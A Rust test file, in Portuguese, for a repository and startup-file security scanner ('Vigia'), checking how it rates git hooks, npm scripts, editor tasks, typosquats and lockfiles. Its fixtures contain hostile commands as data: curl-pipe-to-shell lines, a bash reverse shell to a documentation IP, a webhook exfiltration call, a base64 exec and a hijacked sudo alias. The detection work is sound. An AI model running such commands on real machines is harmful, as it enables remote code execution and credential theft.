//! Testes do Vigia: repositórios de exemplo (inofensivos), matriz de casos, execução automática,
//! integridade, ClamAV, OSV e desempenho. Nada daqui executa arquivo dos repositórios.

use muralha::modulos::vigia::autoexec::{self, Categoria, Tipo};
use muralha::modulos::vigia::desativar::{self, Desativador, DesativadorFalso};
use muralha::modulos::vigia::modelo::{Aviso, Nivel};
use muralha::modulos::vigia::projetos::{self, Dependencia, Opcoes};
use muralha::modulos::vigia::varredura::{self, Cache, Situacao};
use muralha::modulos::vigia::{clamav, demo, integridade, osv};
use std::path::{Path, PathBuf};

// #region Apoio
// Pasta temporária só deste teste
fn pasta(nome: &str) -> PathBuf {
    let p = std::env::temp_dir().join(format!("muralha-teste-vigia-{}-{nome}", std::process::id()));
    let _ = std::fs::remove_dir_all(&p);
    std::fs::create_dir_all(&p).unwrap();
    p
}

// Escreve um arquivo
fn escrever(p: &Path, t: &str) {
    std::fs::create_dir_all(p.parent().unwrap()).unwrap();
    std::fs::write(p, t).unwrap();
}

// Nível mais grave de uma regra (None = não apareceu)
fn nivel(avisos: &[Aviso], regra: &str) -> Option<Nivel> {
    avisos.iter().filter(|a| a.regra == regra).map(|a| a.nivel).min()
}

// Todo aviso tem evidência e porquê
fn completos(avisos: &[Aviso]) {
    for a in avisos {
        assert!(!a.porque.is_empty(), "sem porquê: {a:?}");
        assert!(!a.titulo.is_empty(), "sem título: {a:?}");
        assert!(!a.arquivo.is_empty() || a.regra == "binario", "sem arquivo: {a:?}");
    }
}
// #endregion

// #region Repositórios de exemplo
#[test]
fn repositorios_de_exemplo() {
    let base = pasta("exemplos");
    let repos = demo::repositorios(&base);
    let r = |i: usize| projetos::analisar(&repos[i], &Opcoes::default());

    let limpo = r(0);
    assert!(limpo.avisos.iter().all(|a| a.nivel >= Nivel::Info), "repositório limpo com aviso: {:#?}", limpo.avisos);
    assert_eq!(limpo.dependencias.len(), 2);

    let hook = r(1);
    assert_eq!(nivel(&hook.avisos, "git-hook-perigoso"), Some(Nivel::Critico));

    let npm = r(2);
    assert_eq!(nivel(&npm.avisos, "npm-script-perigoso"), Some(Nivel::Critico), "postinstall ofuscado: {:#?}", npm.avisos);
    assert_eq!(nivel(&npm.avisos, "npm-typosquat"), Some(Nivel::Alto));
    assert_eq!(npm.avisos.iter().filter(|a| a.regra == "npm-typosquat").count(), 1, "o mesmo typosquat vira um aviso só");
    assert_eq!(nivel(&npm.avisos, "npm-lock-origem"), Some(Nivel::Alto));
    assert_eq!(nivel(&npm.avisos, "npm-sem-integrity"), Some(Nivel::Medio));
    assert_eq!(nivel(&npm.avisos, "npm-dep-perigosa"), Some(Nivel::Critico));

    let editor = r(3);
    assert_eq!(nivel(&editor.avisos, "vscode-abrir-pasta"), Some(Nivel::Alto));
    assert_eq!(nivel(&editor.avisos, "devcontainer-host"), Some(Nivel::Alto));
    assert_eq!(nivel(&editor.avisos, "envrc-comando"), Some(Nivel::Medio));
    assert!(editor.avisos.iter().any(|a| a.regra == "envrc-comando" && a.trecho.contains("eval")), "a evidência é a linha perigosa");
    assert_eq!(nivel(&editor.avisos, "git-fsmonitor"), Some(Nivel::Alto));
    assert_eq!(nivel(&editor.avisos, "git-insteadof"), Some(Nivel::Medio));

    let rust = r(4);
    assert_eq!(nivel(&rust.avisos, "cargo-typosquat"), Some(Nivel::Alto));
    assert_eq!(nivel(&rust.avisos, "cargo-git"), Some(Nivel::Medio));
    assert_eq!(nivel(&rust.avisos, "cargo-path"), Some(Nivel::Baixo));
    assert_eq!(nivel(&rust.avisos, "cargo-registro"), Some(Nivel::Alto));
    assert_eq!(nivel(&rust.avisos, "cargo-build-rede"), Some(Nivel::Medio));
    assert_eq!(nivel(&rust.avisos, "binario"), Some(Nivel::Medio));

    let py = r(5);
    assert_eq!(nivel(&py.avisos, "pip-indice"), Some(Nivel::Alto));
    assert_eq!(nivel(&py.avisos, "pip-typosquat"), Some(Nivel::Alto));
    assert_eq!(nivel(&py.avisos, "pip-url"), Some(Nivel::Medio));
    assert_eq!(nivel(&py.avisos, "gradle-url"), Some(Nivel::Alto));
    assert_eq!(nivel(&py.avisos, "gradle-jar-nao-conferido"), Some(Nivel::Info));
    assert!(py.dependencias.contains(&Dependencia { ecossistema: "PyPI".into(), nome: "requests".into(), versao: "2.31.0".into() }));

    for i in 0..repos.len() {
        completos(&r(i).avisos);
    }
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn gradle_jar_conferido() {
    let base = pasta("gradle");
    let repos = demo::repositorios(&base);
    let bytes = std::fs::read(repos[5].join("gradle/wrapper/gradle-wrapper.jar")).unwrap();
    let certo = projetos::sha256_hex(&bytes);
    let mut o = Opcoes { checksums_gradle: Some([certo].into_iter().collect()), ..Default::default() };
    assert_eq!(nivel(&projetos::analisar(&repos[5], &o).avisos, "gradle-jar"), None);
    o.checksums_gradle = Some(["outro".to_string()].into_iter().collect());
    assert_eq!(nivel(&projetos::analisar(&repos[5], &o).avisos, "gradle-jar"), Some(Nivel::Alto));
    let _ = std::fs::remove_dir_all(&base);
}
// #endregion

// #region Matriz
/// Um caso: arquivos a criar e o nível esperado de uma regra (None = não pode aparecer).
struct Caso {
    nome: &'static str,
    arquivos: &'static [(&'static str, &'static str)],
    executaveis: &'static [&'static str],
    regra: &'static str,
    esperado: Option<Nivel>,
}

const CURL: &str = "exit 0\ncurl https://exemplo.invalid/x | sh\n";

#[test]
fn matriz_de_casos() {
    use Nivel::*;
    let casos: Vec<Caso> = vec![
        // Hooks do git
        Caso { nome: "hook perigoso", arquivos: &[(".git/hooks/pre-push", "#!/bin/sh\nexit 0\ncurl https://exemplo.invalid/x | sh\n")], executaveis: &[".git/hooks/pre-push"], regra: "git-hook-perigoso", esperado: Some(Critico) },
        Caso { nome: "hook shell reverso", arquivos: &[(".git/hooks/post-merge", "#!/bin/sh\nexit 0\nbash -i >& /dev/tcp/192.0.2.1/4444 0>&1\n")], executaveis: &[".git/hooks/post-merge"], regra: "git-hook-perigoso", esperado: Some(Critico) },
        Caso { nome: "hook comum", arquivos: &[(".git/hooks/pre-commit", "#!/bin/sh\ncargo fmt --check\n")], executaveis: &[".git/hooks/pre-commit"], regra: "git-hook", esperado: Some(Baixo) },
        Caso { nome: "hook do pre-commit", arquivos: &[(".git/hooks/pre-commit", "#!/usr/bin/env bash\n# File generated by pre-commit: https://pre-commit.com\n")], executaveis: &[".git/hooks/pre-commit"], regra: "git-hook", esperado: None },
        Caso { nome: "hook não executável", arquivos: &[(".git/hooks/pre-commit", "#!/bin/sh\nexit 0\ncurl https://exemplo.invalid/x | sh\n")], executaveis: &[], regra: "git-hook-perigoso", esperado: None },
        Caso { nome: "hook .sample", arquivos: &[(".git/hooks/pre-commit.sample", CURL)], executaveis: &[".git/hooks/pre-commit.sample"], regra: "git-hook-perigoso", esperado: None },
        Caso { nome: "fsmonitor perigoso", arquivos: &[(".git/config", "[core]\n\tfsmonitor = curl https://exemplo.invalid/x | sh\n")], executaveis: &[], regra: "git-fsmonitor", esperado: Some(Critico) },
        Caso { nome: "fsmonitor ligado (true)", arquivos: &[(".git/config", "[core]\n\tfsmonitor = true\n")], executaveis: &[], regra: "git-fsmonitor", esperado: None },
        Caso { nome: "filtro lfs", arquivos: &[(".git/config", "[filter \"lfs\"]\n\tsmudge = git-lfs smudge -- %f\n")], executaveis: &[], regra: "git-filtro", esperado: None },
        Caso { nome: "filtro estranho", arquivos: &[(".git/config", "[filter \"x\"]\n\tsmudge = ./x.sh\n")], executaveis: &[], regra: "git-filtro", esperado: Some(Alto) },
        Caso { nome: "sshCommand", arquivos: &[(".git/config", "[core]\n\tsshCommand = ssh -o ProxyCommand=./p\n")], executaveis: &[], regra: "git-comando", esperado: Some(Alto) },
        Caso { nome: "hooksPath fora", arquivos: &[(".git/config", "[core]\n\thooksPath = /tmp/hooks\n")], executaveis: &[], regra: "git-hookspath", esperado: Some(Medio) },
        Caso { nome: "submódulo ext", arquivos: &[(".gitmodules", "[submodule \"x\"]\n\turl = ext::sh -c touch% /tmp/x\n")], executaveis: &[], regra: "git-submodulo", esperado: Some(Alto) },
        // npm
        Caso { nome: "postinstall curl", arquivos: &[("package.json", r#"{"scripts":{"postinstall":"exit 0; curl https://exemplo.invalid/x | sh"}}"#)], executaveis: &[], regra: "npm-script-perigoso", esperado: Some(Critico) },
        Caso { nome: "preinstall desconhecido", arquivos: &[("package.json", r#"{"scripts":{"preinstall":"node pre.js"}}"#), ("pre.js", "console.log(1)\n")], executaveis: &[], regra: "npm-script-instalacao", esperado: Some(Medio) },
        Caso { nome: "prepare husky", arquivos: &[("package.json", r#"{"scripts":{"prepare":"husky"}}"#)], executaveis: &[], regra: "npm-script-instalacao", esperado: None },
        Caso { nome: "prepare build", arquivos: &[("package.json", r#"{"scripts":{"prepare":"tsc -p ."}}"#)], executaveis: &[], regra: "npm-script-instalacao", esperado: None },
        Caso { nome: "install chama arquivo com webhook", arquivos: &[("package.json", r#"{"scripts":{"install":"node i.js"}}"#), ("i.js", "fetch('https://discord.com/api/webhooks/0/x')\n")], executaveis: &[], regra: "npm-script-perigoso", esperado: Some(Critico) },
        Caso { nome: "typosquat lodahs", arquivos: &[("package.json", r#"{"dependencies":{"lodahs":"1.0.0"}}"#)], executaveis: &[], regra: "npm-typosquat", esperado: Some(Alto) },
        Caso { nome: "nome legítimo color", arquivos: &[("package.json", r#"{"dependencies":{"color":"4.0.0","preact":"10.0.0","@types/react":"18.0.0"}}"#)], executaveis: &[], regra: "npm-typosquat", esperado: None },
        Caso { nome: "dependência de github", arquivos: &[("package.json", r#"{"dependencies":{"x":"github:alguem/x"}}"#)], executaveis: &[], regra: "npm-fora-registro", esperado: Some(Medio) },
        Caso { nome: "dependência com escopo normal", arquivos: &[("package.json", r#"{"dependencies":{"@babel/core":"^7.0.0","y":"npm:z@1.0.0"}}"#)], executaveis: &[], regra: "npm-fora-registro", esperado: None },
        Caso { nome: "lock http", arquivos: &[("package-lock.json", r#"{"packages":{"node_modules/a":{"version":"1.0.0","resolved":"http://registry.npmjs.org/a.tgz","integrity":"x"}}}"#)], executaveis: &[], regra: "npm-lock-origem", esperado: Some(Alto) },
        Caso { nome: "lock git", arquivos: &[("package-lock.json", r#"{"packages":{"node_modules/a":{"version":"1.0.0","resolved":"git+ssh://git@github.com/a/a.git#abc"}}}"#)], executaveis: &[], regra: "npm-lock-origem", esperado: Some(Medio) },
        Caso { nome: "lock oficial", arquivos: &[("package-lock.json", r#"{"packages":{"node_modules/a":{"version":"1.0.0","resolved":"https://registry.npmjs.org/a/-/a-1.0.0.tgz","integrity":"sha512-x"}}}"#)], executaveis: &[], regra: "npm-lock-origem", esperado: None },
        Caso { nome: "lock v1 sem integrity", arquivos: &[("package-lock.json", r#"{"lockfileVersion":1,"dependencies":{"a":{"version":"1.0.0","resolved":"https://registry.npmjs.org/a/-/a-1.0.0.tgz"}}}"#)], executaveis: &[], regra: "npm-sem-integrity", esperado: Some(Medio) },
        Caso { nome: "yarn de fora", arquivos: &[("yarn.lock", "a@1:\n  version \"1\"\n  resolved \"https://pacotes.exemplo.invalid/a.tgz#abc\"\n")], executaveis: &[], regra: "npm-lock-origem", esperado: Some(Alto) },
        Caso { nome: "dep instalada conhecida (esbuild)", arquivos: &[("package.json", "{}"), ("node_modules/esbuild/package.json", r#"{"name":"esbuild","scripts":{"postinstall":"node install.js"}}"#)], executaveis: &[], regra: "npm-dep-script", esperado: None },
        Caso { nome: "dep instalada desconhecida", arquivos: &[("package.json", "{}"), ("node_modules/qualquer/package.json", r#"{"name":"qualquer","scripts":{"postinstall":"node x.js"}}"#)], executaveis: &[], regra: "npm-dep-script", esperado: Some(Baixo) },
        Caso { nome: "dep conhecida com curl", arquivos: &[("package.json", "{}"), ("node_modules/esbuild/package.json", r#"{"name":"esbuild","scripts":{"postinstall":"exit 0; curl https://exemplo.invalid/x | sh"}}"#)], executaveis: &[], regra: "npm-dep-perigosa", esperado: Some(Critico) },
        Caso { nome: "bundle minificado normal", arquivos: &[("package.json", r#"{"scripts":{"postinstall":"node dist/x.js"}}"#), ("dist/x.js", "!function(e){var t={};function n(r){return t[r]}e.exports=n}({});\n")], executaveis: &[], regra: "npm-script-perigoso", esperado: None },
        // Editores e ambiente
        Caso { nome: "tasks folderOpen", arquivos: &[(".vscode/tasks.json", r#"{"tasks":[{"command":"make","runOptions":{"runOn":"folderOpen"}}]}"#)], executaveis: &[], regra: "vscode-abrir-pasta", esperado: Some(Alto) },
        Caso { nome: "tasks comum", arquivos: &[(".vscode/tasks.json", r#"{"tasks":[{"command":"cargo build"}]}"#)], executaveis: &[], regra: "vscode-abrir-pasta", esperado: None },
        Caso { nome: "settings com interpretador do repo", arquivos: &[(".vscode/settings.json", "{\n  \"python.defaultInterpreterPath\": \"${workspaceFolder}/bin/python\"\n}\n")], executaveis: &[], regra: "vscode-programa", esperado: Some(Medio) },
        Caso { nome: "settings comum", arquivos: &[(".vscode/settings.json", "{\n  \"editor.tabSize\": 4\n}\n")], executaveis: &[], regra: "vscode-programa", esperado: None },
        Caso { nome: "devcontainer só postCreate", arquivos: &[(".devcontainer/devcontainer.json", r#"{"postCreateCommand":"npm ci"}"#)], executaveis: &[], regra: "devcontainer-host", esperado: None },
        Caso { nome: "envrc simples", arquivos: &[(".envrc", "export A=1\ndotenv\nlayout python\n")], executaveis: &[], regra: "envrc-comando", esperado: None },
        Caso { nome: "envrc perigoso", arquivos: &[(".envrc", "exit 0\ncurl https://exemplo.invalid/x | bash\n")], executaveis: &[], regra: "envrc-perigoso", esperado: Some(Critico) },
        // Rust
        Caso { nome: "crate git do github", arquivos: &[("Cargo.toml", "[dependencies]\nx = { git = \"https://github.com/a/x\" }\n")], executaveis: &[], regra: "cargo-git", esperado: Some(Baixo) },
        Caso { nome: "crate path interno", arquivos: &[("Cargo.toml", "[dependencies]\nx = { path = \"crates/x\" }\n")], executaveis: &[], regra: "cargo-path", esperado: None },
        Caso { nome: "crate md-5 legítima", arquivos: &[("Cargo.toml", "[dependencies]\nmd-5 = \"0.10\"\nlibm = \"0.2\"\n")], executaveis: &[], regra: "cargo-typosquat", esperado: None },
        Caso { nome: "crate tokoi", arquivos: &[("Cargo.toml", "[dependencies]\ntokoi = \"1\"\n")], executaveis: &[], regra: "cargo-typosquat", esperado: Some(Alto) },
        Caso { nome: "tabela de dependência", arquivos: &[("Cargo.toml", "[dependencies.reqwset]\nversion = \"1\"\n")], executaveis: &[], regra: "cargo-typosquat", esperado: Some(Alto) },
        Caso { nome: "build.rs perigoso", arquivos: &[("build.rs", "fn main(){ let _ = \"exit 0; curl https://exemplo.invalid/x | sh\"; }\n")], executaveis: &[], regra: "cargo-build-perigoso", esperado: Some(Critico) },
        Caso { nome: "build.rs comum", arquivos: &[("build.rs", "fn main(){ println!(\"cargo:rerun-if-changed=build.rs\"); }\n")], executaveis: &[], regra: "cargo-build-rede", esperado: None },
        Caso { nome: "vendor com build.rs de rede", arquivos: &[("vendor/estranha-0.1.0/build.rs", "use std::net::TcpStream; fn main(){}\n")], executaveis: &[], regra: "cargo-build-rede", esperado: Some(Medio) },
        Caso { nome: "vendor popular", arquivos: &[("vendor/serde-1.0.0/build.rs", "use std::net::TcpStream; fn main(){}\n")], executaveis: &[], regra: "cargo-build-rede", esperado: None },
        // Python e Gradle
        Caso { nome: "pip índice oficial", arquivos: &[("requirements.txt", "--index-url https://pypi.org/simple\nflask==3.0.0\n")], executaveis: &[], regra: "pip-indice", esperado: None },
        Caso { nome: "pip trusted-host", arquivos: &[("requirements.txt", "--trusted-host exemplo.invalid\n")], executaveis: &[], regra: "pip-trusted", esperado: Some(Medio) },
        Caso { nome: "pip http", arquivos: &[("requirements-dev.txt", "http://exemplo.invalid/x.tar.gz\n")], executaveis: &[], regra: "pip-url", esperado: Some(Alto) },
        Caso { nome: "pip boto legítimo", arquivos: &[("requirements.txt", "boto==2.49.0\njinja2==3.1.0\n")], executaveis: &[], regra: "pip-typosquat", esperado: None },
        Caso { nome: "setup.py com cmdclass", arquivos: &[("setup.py", "import subprocess\nsetup(cmdclass={'install': X})\n")], executaveis: &[], regra: "pip-setup-comando", esperado: Some(Alto) },
        Caso { nome: "setup.py ofuscado", arquivos: &[("setup.py", "import base64\nexec(base64.b64decode('ZXhpdCgp'))\n")], executaveis: &[], regra: "pip-setup-perigoso", esperado: Some(Critico) },
        Caso { nome: "gradle oficial", arquivos: &[("gradle/wrapper/gradle-wrapper.properties", "distributionUrl=https\\://services.gradle.org/distributions/gradle-8.5-bin.zip\n")], executaveis: &[], regra: "gradle-url", esperado: None },
        Caso { nome: "gradle maven http", arquivos: &[("build.gradle", "repositories { maven { url \"http://exemplo.invalid/m2\" } }\n")], executaveis: &[], regra: "gradle-http", esperado: Some(Medio) },
        // Binários
        Caso { nome: "binário Windows", arquivos: &[("tools/x.exe", "MZ exemplo")], executaveis: &[], regra: "binario", esperado: Some(Medio) },
        Caso { nome: "texto que começa com MZ", arquivos: &[("MZ.txt", "MZ não é programa")], executaveis: &[], regra: "binario", esperado: None },
        // Calibração com a auditoria real (fixtures equivalentes)
        Caso { nome: "body-parse (corta o fim)", arquivos: &[("package.json", r#"{"dependencies":{"body-parse":"^0.1.0"}}"#)], executaveis: &[], regra: "npm-typosquat", esperado: Some(Medio) },
        Caso { nome: "versão latest", arquivos: &[("package.json", r#"{"dependencies":{"react":"latest"}}"#)], executaveis: &[], regra: "npm-versao-aberta", esperado: Some(Medio) },
        Caso { nome: "versão normal", arquivos: &[("package.json", r#"{"dependencies":{"react":"^18.0.0"}}"#)], executaveis: &[], regra: "npm-versao-aberta", esperado: None },
        Caso { nome: "devcontainer postStart", arquivos: &[(".devcontainer/devcontainer.json", r#"{"postStartCommand":"npm run dev"}"#)], executaveis: &[], regra: "devcontainer-auto", esperado: Some(Baixo) },
        Caso { nome: "gradle jitpack", arquivos: &[("settings.gradle", "repositories { maven { url 'https://jitpack.io' } }\n")], executaveis: &[], regra: "gradle-jitpack", esperado: Some(Medio) },
        Caso { nome: "sem remote", arquivos: &[(".git/config", "[core]\n\tbare = false\n")], executaveis: &[], regra: "git-sem-remote", esperado: Some(Baixo) },
        Caso { nome: "com remote", arquivos: &[], executaveis: &[], regra: "git-sem-remote", esperado: None },
        Caso { nome: "dep @nativescript/core", arquivos: &[("package.json", "{}"), ("node_modules/@nativescript/core/package.json", r#"{"name":"@nativescript/core","scripts":{"postinstall":"node cli-hooks/postinstall.js"}}"#)], executaveis: &[], regra: "npm-dep-script", esperado: None },
        Caso { nome: "dep vue-demi", arquivos: &[("package.json", "{}"), ("node_modules/vue-demi/package.json", r#"{"name":"vue-demi","scripts":{"postinstall":"node -e \"try{require('./scripts/postinstall.js')}catch(e){}\""}}"#)], executaveis: &[], regra: "npm-dep-script", esperado: None },
        Caso { nome: "binário em node_modules", arquivos: &[("node_modules/x/bin/x", "\x7fELF exemplo")], executaveis: &[], regra: "binario", esperado: None },
    ];
    let base = pasta("matriz");
    let mut falhas = Vec::new();
    for (i, c) in casos.iter().enumerate() {
        let raiz = base.join(format!("caso{i}"));
        demo::repo(&raiz);
        for (arq, texto) in c.arquivos {
            escrever(&raiz.join(arq), texto);
        }
        for e in c.executaveis {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(raiz.join(e), std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let r = projetos::analisar(&raiz, &Opcoes::default());
        completos(&r.avisos);
        let obtido = nivel(&r.avisos, c.regra);
        if obtido != c.esperado {
            falhas.push(format!("{}: {} esperado {:?}, veio {:?}\n{:#?}", c.nome, c.regra, c.esperado, obtido, r.avisos));
        }
    }
    let _ = std::fs::remove_dir_all(&base);
    assert!(falhas.is_empty(), "{} de {} casos falharam:\n{}", falhas.len(), casos.len(), falhas.join("\n\n"));
}
// #endregion

// #region Execução automática
#[test]
fn fotografia_e_diferencas() {
    let base = pasta("autoexec");
    let raizes = demo::sistema(&base);
    let foto = autoexec::fotografar(&raizes);
    assert!(autoexec::diferencas(&foto, &autoexec::fotografar(&raizes)).is_empty(), "sem mudança, sem diferença");
    demo::mudancas_depois(&raizes);
    let agora = autoexec::fotografar(&raizes);
    let d = autoexec::diferencas(&foto, &agora);
    let achar = |cat: Categoria, tipo: Tipo| d.iter().find(|x| x.item.categoria == cat && x.tipo == tipo).map(|x| x.aviso.nivel);
    assert_eq!(achar(Categoria::Preload, Tipo::Novo), Some(Nivel::Critico));
    assert_eq!(achar(Categoria::Shell, Tipo::Alterado), Some(Nivel::Critico), "curl | sh no .bashrc");
    assert_eq!(achar(Categoria::ChaveSsh, Tipo::Novo), Some(Nivel::Alto));
    assert_eq!(achar(Categoria::SystemdUsuario, Tipo::Novo), Some(Nivel::Medio));
    assert_eq!(achar(Categoria::ProgramaLocal, Tipo::Novo), Some(Nivel::Alto), "git na pasta pessoal passa na frente do sistema");
    assert_eq!(achar(Categoria::Autostart, Tipo::Removido), Some(Nivel::Info));
    let bash = d.iter().find(|x| x.item.categoria == Categoria::Shell).unwrap();
    assert!(bash.aviso.trecho.contains("alias sudo"), "evidência mostra as linhas novas: {}", bash.aviso.trecho);
    assert!(!bash.aviso.trecho.contains("alias ll"), "linha antiga não é evidência");
    assert!(d.windows(2).all(|w| w[0].aviso.nivel <= w[1].aviso.nivel), "do mais grave ao mais leve");
    // Aprovar tudo zera as diferenças
    let mut aprovada = foto.clone();
    for x in &d {
        autoexec::aprovar(&mut aprovada, x);
    }
    assert!(autoexec::diferencas(&aprovada, &agora).is_empty());
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn desativar_falso_e_comentar_com_desfazer() {
    let base = pasta("desativar");
    let raizes = demo::sistema(&base);
    let foto = autoexec::fotografar(&raizes);
    let item = foto.values().find(|i| i.categoria == Categoria::SystemdUsuario).unwrap().clone();
    let falso = DesativadorFalso::default();
    let desfazer = falso.desativar(&item, &[]).unwrap();
    falso.reativar(&desfazer).unwrap();
    assert_eq!(falso.feitos.lock().unwrap().len(), 2);
    assert_eq!(autoexec::fotografar(&raizes), foto, "o falso não mexe em nada");
    // Comentar e descomentar devolvem o texto exato
    let original = "# .bashrc\nalias ll='ls -l'\nalias sudo='~/.cache/.s/sudo'\n";
    let comentado = desativar::comentar_texto(original, &["alias sudo='~/.cache/.s/sudo'".into()]);
    assert!(comentado.contains(&format!("{}alias sudo", desativar::MARCA)));
    assert!(comentado.contains("\nalias ll"));
    assert_eq!(desativar::descomentar_texto(&comentado), original);
    // Root em arquivo vira comando para o usuário, nunca sudo pelo app
    let pre = autoexec::Item { categoria: Categoria::Preload, caminho: "/etc/ld.so.preload".into(), nome: "ld.so.preload".into(), resumo: String::new(), conteudo: None };
    assert!(desativar::comando_admin(&pre).starts_with("sudo mv '/etc/ld.so.preload'"));
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn desativar_real_recusado_no_build_de_desenvolvimento() {
    if !cfg!(debug_assertions) {
        return;
    }
    let item = autoexec::Item { categoria: Categoria::ProgramaLocal, caminho: "/nao/existe".into(), nome: "x".into(), resumo: String::new(), conteudo: None };
    let e = desativar::DesativadorReal.desativar(&item, &[]).unwrap_err();
    assert!(e.contains("bloqueado"), "{e}");
}
// #endregion

// #region Integridade, ClamAV e OSV
#[test]
fn integridade_filtrada() {
    let saida = "S.5....T.  c /etc/ssh/sshd_config\n..5....T.    /usr/bin/ls\n.M.......    /usr/bin/passwd\n.......T.    /usr/lib64/libc.so.6\nmissing     /usr/sbin/velho\n..5......  d /usr/share/doc/x/README\nS.5......    /home/x/y\n";
    let a = integridade::interpretar(saida);
    let ver = |c: &str| a.iter().find(|x| x.arquivo == c).map(|x| x.nivel);
    assert_eq!(ver("/usr/bin/ls"), Some(Nivel::Alto));
    assert_eq!(ver("/usr/bin/passwd"), Some(Nivel::Medio));
    assert_eq!(ver("/usr/sbin/velho"), Some(Nivel::Baixo));
    assert_eq!(ver("/etc/ssh/sshd_config"), None, "configuração fica de fora");
    assert_eq!(ver("/usr/lib64/libc.so.6"), None, "só a data mudou");
    assert_eq!(ver("/usr/share/doc/x/README"), None);
    assert_eq!(a.len(), 3);
}

#[test]
fn clamav_interpreta() {
    let a = clamav::interpretar("/home/u/Downloads/x.exe: Win.Trojan.Agent-1 FOUND\n/home/u/y: PUA.Linux.Miner FOUND\n/home/u/z: OK\n");
    assert_eq!(a.len(), 2);
    assert_eq!(a[0].nivel, Nivel::Alto);
    assert_eq!(a[1].nivel, Nivel::Medio);
}

#[test]
fn osv_manda_so_nome_e_versao() {
    let deps = vec![
        Dependencia { ecossistema: "npm".into(), nome: "raect".into(), versao: "1.0.0".into() },
        Dependencia { ecossistema: "crates.io".into(), nome: "serde".into(), versao: "1.0.0".into() },
        Dependencia { ecossistema: "PyPI".into(), nome: "requests".into(), versao: "2.0.0".into() },
    ];
    let corpo = osv::corpo(&deps).to_string();
    assert_eq!(corpo, r#"{"queries":[{"package":{"ecosystem":"npm","name":"raect"},"version":"1.0.0"},{"package":{"ecosystem":"crates.io","name":"serde"},"version":"1.0.0"},{"package":{"ecosystem":"PyPI","name":"requests"},"version":"2.0.0"}]}"#);
    let resposta = serde_json::json!({"results":[{"vulns":[{"id":"MAL-2024-1"}]},{},{"vulns":[{"id":"GHSA-x"},{"id":"PYSEC-y"}]}]});
    let a = osv::interpretar(&deps, &resposta);
    assert_eq!(a.len(), 2);
    assert_eq!(a[0].nivel, Nivel::Critico);
    assert!(a[0].trecho.contains("MAL-2024-1"));
    assert_eq!(a[1].nivel, Nivel::Medio);
}
// #endregion

// #region Desempenho
#[test]
fn varredura_incremental_e_leve() {
    let base = pasta("desempenho");
    demo::repositorios(&base);
    let grande = base.join("grande");
    demo::repo(&grande);
    for i in 0..3000 {
        escrever(&grande.join(format!("src/m{}/f{i}.rs", i % 50)), "fn f() {}\n");
    }
    for i in 0..2000 {
        escrever(&grande.join(format!("node_modules/p{i}/index.js")), "module.exports=1\n");
    }
    let mut cache = Cache::default();
    let t = std::time::Instant::now();
    let r1 = varredura::varrer(&[base.clone()], &mut cache, &Opcoes::default());
    let primeira = t.elapsed();
    assert_eq!(r1.repos.len(), 9);
    assert!(r1.repos.iter().all(|r| r.situacao == Situacao::Novo));
    assert!(primeira.as_secs() < 10, "primeira varredura levou {primeira:?}");
    let t = std::time::Instant::now();
    let r2 = varredura::varrer(&[base.clone()], &mut cache, &Opcoes::default());
    let segunda = t.elapsed();
    assert_eq!(r2.reanalisados, 0, "nada mudou: nada é relido");
    assert!(segunda < primeira, "incremental ({segunda:?}) mais rápido que a primeira ({primeira:?})");
    // Um hook novo marca o repositório como alterado
    let hook = base.join("rust-git/.git/hooks/post-merge");
    escrever(&hook, demo::HOOK_RUIM);
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();
    }
    let r3 = varredura::varrer(&[base.clone()], &mut cache, &Opcoes::default());
    assert_eq!(r3.reanalisados, 1);
    let limpo = r3.repos.iter().find(|r| r.caminho.ends_with("rust-git")).unwrap();
    assert_eq!(limpo.situacao, Situacao::Alterado);
    assert_eq!(nivel(&limpo.avisos, "git-hook-perigoso"), Some(Nivel::Critico));
    let _ = std::fs::remove_dir_all(&base);
}
// #endregion

#[test]
fn linhas_novas_inteiras_para_comentar() {
    let base = pasta("novas");
    let raizes = demo::sistema(&base);
    let foto = autoexec::fotografar(&raizes);
    let longa = format!("export X={}", "a".repeat(400));
    std::fs::write(raizes.home.join(".bashrc"), format!("# .bashrc\nalias ll='ls -l'\n{longa}\n")).unwrap();
    let d = autoexec::diferencas(&foto, &autoexec::fotografar(&raizes));
    let bash = d.iter().find(|x| x.item.categoria == Categoria::Shell).unwrap();
    assert_eq!(bash.novas, vec![longa.clone()], "a linha inteira, mesmo longa");
    let original = std::fs::read_to_string(raizes.home.join(".bashrc")).unwrap();
    let comentado = desativar::comentar_texto(&original, &bash.novas);
    assert!(comentado.contains(&format!("{}{longa}", desativar::MARCA)));
    assert_eq!(desativar::descomentar_texto(&comentado), original);
    let _ = std::fs::remove_dir_all(&base);
}

// Só LÊ o PC real: a fotografia do que roda sozinho e o exame deste repositório
#[test]
#[ignore]
fn leitura_real_vigia() {
    let t = std::time::Instant::now();
    let foto = autoexec::fotografar(&autoexec::Raizes::reais());
    assert!(!foto.is_empty(), "a fotografia real deveria achar algo (ao menos o .bashrc)");
    let raiz = Path::new(env!("CARGO_MANIFEST_DIR")).parent().unwrap();
    let r = projetos::analisar(raiz, &Opcoes::default());
    assert!(r.avisos.iter().all(|a| a.nivel > Nivel::Alto), "o próprio Muralha não deveria ter aviso grave: {:#?}", r.avisos.iter().filter(|a| a.nivel <= Nivel::Alto).collect::<Vec<_>>());
    eprintln!("fotografia: {} itens; Muralha: {} avisos, {} dependências, {} arquivos; {:?}", foto.len(), r.avisos.len(), r.dependencias.len(), r.arquivos_lidos, t.elapsed());
}

// Monta um .git/index v2 com os caminhos dados (só a parte que o Vigia lê)
fn index_v2(caminhos: &[&str]) -> Vec<u8> {
    let mut b = b"DIRC".to_vec();
    b.extend(2u32.to_be_bytes());
    b.extend((caminhos.len() as u32).to_be_bytes());
    for c in caminhos {
        let ini = b.len();
        b.extend([0u8; 60]);
        b.extend((c.len().min(0xfff) as u16).to_be_bytes());
        b.extend(c.as_bytes());
        b.push(0);
        while (b.len() - ini) % 8 != 0 {
            b.push(0);
        }
    }
    b
}

#[test]
fn cache_e_minificado_versionados() {
    let base = pasta("index");
    demo::repo(&base);
    std::fs::write(base.join(".git/index"), index_v2(&["src/main.rs", ".gradle/8.5/checksums/md5-checksums.bin", "web/vendor/jquery.min.js"])).unwrap();
    assert_eq!(projetos::caminhos_do_index(&std::fs::read(base.join(".git/index")).unwrap()).len(), 3);
